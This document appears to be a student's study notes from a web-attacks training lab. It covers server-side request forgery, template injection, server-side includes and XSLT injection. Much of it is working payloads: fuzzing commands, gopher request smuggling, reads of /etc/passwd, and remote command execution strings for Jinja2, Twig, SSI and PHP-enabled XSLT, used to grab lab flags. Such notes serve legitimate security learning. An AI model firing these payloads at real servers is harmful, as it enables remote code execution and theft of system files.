### SSRF
This occurs when a website is dependent on another website to fetch data.
Server-side request forgery is the process of using the vulnerable server (often web-app) as a trusted intermediate to reach internal resources unavailable otherwise.
To do so, the attacker must make a crafted request to the web-app containing a payload aimed at the internal resources. Upon examining sane request made through the website, you might encounter these by stumbling on a parameter that make calls to API or internal servers.
![[Pasted image 20261203005134.png]]

##### Identify SSRF
Replace the parameter url with your ip where a listener is opened.
```
dataserver=http://ip:8000/ssrf&date=2024-01-01
```
If you receive the response in your listener that means ssrf is present.

To determine whether the HTTP response reflects the SSRF response to us, let us point the web application to itself by providing the URL `http://127.0.0.1/index.php`
Since the code is displayed to us that means that ==🟡SSRF is not blind==.

Furthermore you should also enumerate the ports to see which active services are present
```
ffuf -w ./ports.txt -u http://172.17.0.2/index.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "dateserver=http://127.0.0.1:FUZZ/&date=2024-01-01" -fr "Failed to connect to"
```

###### Task
```
dateserver=http://10.10.14.130:8000&date=2024-01-01

dateserver=http://127.0.0.1/index.php&date=2024-01-01

```

```
ffuf -w ./ports.txt -u http://10.129.222.137/index.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "dateserver=http://127.0.0.1:FUZZ/&date=2024-01-01" -fr "Failed to connect to"
```
Port 80, 3306, 8000 are opened.

```
dateserver=http://127.0.0.1:8000/&date=2024-01-01
```
This worked and I got flag.

##### Exploiting SSRF
As we seen that the server fetches data from dataserver.htb. Even if we add that our /etc/hosts we still wont be able to access it. 
It is important to find what parameters exist in dataserver.htb so we can get that content aswell. 
What we can do is use ffuf for this.

```
ffuf -w /opt/SecLists/Discovery/Web-Content/raft-small-words.txt -u http://172.17.0.2/index.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "dateserver=http://dateserver.htb/FUZZ.php&date=2024-01-01" -fr "Server at dateserver.htb Port 80"
```

LFI
Since the URL scheme is a part of URL supplied we can also use the LFI.
```
file:///etc/passwd
```


Gopher
Gopher can be used to send POST request since the http scheme can only serve for GET requests. Inspecting responses from the internal resources can show forms that we could trigger through the Web-server. Assuming an example POST request :
```
POST /admin.php HTTP/1.1Host: dateserver.htbContent-Length: 13Content-Type: application/x-www-form-urlencoded adminpw=admin
```
The gopher payload would look like this.
```
gopher://dateserver.htb:80/_POST%20/admin.php%20HTTP%2F1.1%0D%0AHost:%20dateserver.htb%0D%0AContent-Length:%2013%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0A%0D%0Aadminpw%3Dadmin

```


##### Task
First I used 
```
ffuf -w raft-small-words.txt -u http://10.129.201.127/index.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "dateserver=http://dateserver.htb/FUZZ.php&date=2024-01-01" -fr "Not Found"
```
I found admin.php. When I visited it I got the flag.

###### Blind SSRF




### SSTI
 Server-side Template Injection (SSTI) occurs when an attacker can inject templating code into a template that is later rendered by the server. If an attacker injects malicious code, the server may execute the code during the rendering process, allowing the attacker to take complete control of the server.

##### Identify Template Injection
```
${{<%[%'"}}%\.
```

![[Pasted image 20261203022615.png]]
If the payload was not executed but display as it is we follow red arrow.

##### Exploiting SSTI - Jinja2

Obtain the web application's configuration
```
{{ config.items() }}
```

Dump all available built-in functions
```
{{ self.__init__.__globals__.__builtins__ }}
```

```
{{ self.__init__.__globals__.__builtins__.open("/etc/passwd").read() }}
```

RCE
```
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

#### Twig

obtain a little information about the current template
```
{{ _self }}
```

LFI
```
{{ "/etc/passwd"|file_excerpt(1,-1) }}
```

RCE
```
{{ ['id'] | filter('system') }}
```


#### SSTI Tools
https://github.com/vladko312/SSTImap

```
python3 sstimap.py -u http://172.17.0.2/index.php?name=test
```

```
python3 sstimap.py -u http://172.17.0.2/index.php?name=test --os-shell
```

### Server Side Includes (SSI)
Need to still read how SSI works.
It uses `.shtml`, `.shtm`, and `.stm`

##### Exploit
Our request gets redirected towards the /page.shtml so that means SSI is there.
```
<!--#printenv -->
<!--#exec cmd="id" -->
```
Use the following payloads.

### XSLT 
XSLT stands for **eXtensible Stylesheet Language Transformation**. It reads off XML data to retrieve specific content based on parameters.

- `<xsl:template>`: This element indicates an XSL template. It can contain a `match` attribute that contains a path in the XML document that the template applies to
- `<xsl:value-of>`: This element extracts the value of the XML node specified in the `select` attribute
- `<xsl:for-each>`: This element enables looping over all XML nodes specified in the `select` attribute
- `<xsl:sort>`: This element specifies how to sort elements in a for loop in the `select` argument. Additionally, a sort order may be specified in the `order` argument
- `<xsl:if>`: This element can be used to test for conditions on a node. The condition is specified in the `test` argument.
##### Exploiting
Insert broken XML tag `<`: to try to trigger an error on the server side. If we get one, we have a probable XSLT Injection.

Many functions exists and some are useful to get some information such as version, used lib …

`Version: <xsl:value-of select="system-property('xsl:version')" /><br/>Vendor: <xsl:value-of select="system-property('xsl:vendor')" /><br/>Vendor URL: <xsl:value-of select="system-property('xsl:vendor-url')" /><br/>Product Name: <xsl:value-of select="system-property('xsl:product-name')" /><br/>Product Version: <xsl:value-of select="system-property('xsl:product-version')" />`

### [Local File Inclusion (LFI)](https://haft.fr/Offensive-Security/HTB/CPTS--and--CWES-Notes/file-inclusion#local-file-inclusion-lfi)

_Reading file using unparsed-text :_

`<xsl:value-of select="unparsed-text('/etc/passwd', 'utf-8')" />`

_XSLT injecton using php functions :_

`<xsl:value-of select="php:function('file_get_contents','/etc/passwd')" />`

This example can be applied for RCE :

`<xsl:value-of select="php:function('system','id')" />`



##### Task
![[Pasted image 20261203033329.png]]
As we can see, the name we provide is reflected on the page

http://154.57.164.65:44450/index.php?name=%3Cabc
But this game me 500 error means XSLT might be possible
```
http://154.57.164.65:44450/index.php?name=%3Cxsl:value-of%20select=%22php:function(%27system%27,%27cat${IFS}/flag.txt%27)%22%20/%3E
```
Worked.
